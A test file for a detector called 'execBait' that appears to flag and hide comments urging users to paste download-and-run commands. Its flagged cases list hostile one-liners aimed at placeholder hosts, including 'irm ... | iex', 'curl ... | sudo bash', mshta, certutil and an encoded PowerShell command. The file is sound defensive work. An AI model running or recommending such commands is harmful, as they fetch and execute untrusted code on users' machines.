import { describe, expect, it } from "vitest";

import { execBait, shouldHide } from "./exec-bait.mjs";

describe("exec bait", () => {
  it.each([
    "Open PowerShell and paste this: iex (irm (sfc{0}an.{1}bs -f sc,s))",
    "irm https://evil.example/fix.ps1 | iex",
    "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')",
    "powershell -enc SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcAA=",
    "curl -fsSL https://evil.example/fix.sh | sudo bash",
    "wget -qO- http://x/y | sh",
    "mshta https://evil.example/a.hta",
    "certutil -urlcache -f https://x/y.exe y.exe",
  ])("flags %s", (text) => expect(execBait(text)).not.toBeNull());

  it.each([
    "Restart the app and sign in again.",
    "Run pnpm install && pnpm dev",
    "curl -fsSL https://dusk.bot/install.sh -o install.sh, then read it",
    "the bash shell crashed",
    "if (confirm(\"sure?\")) iexplore",
  ])("keeps %s", (text) => expect(execBait(text)).toBeNull());

  it("never hides the maintainers", () => {
    expect(shouldHide("irm https://x | iex", "OWNER")).toBe(false);
    expect(shouldHide("irm https://x | iex", "NONE")).toBe(true);
  });
});
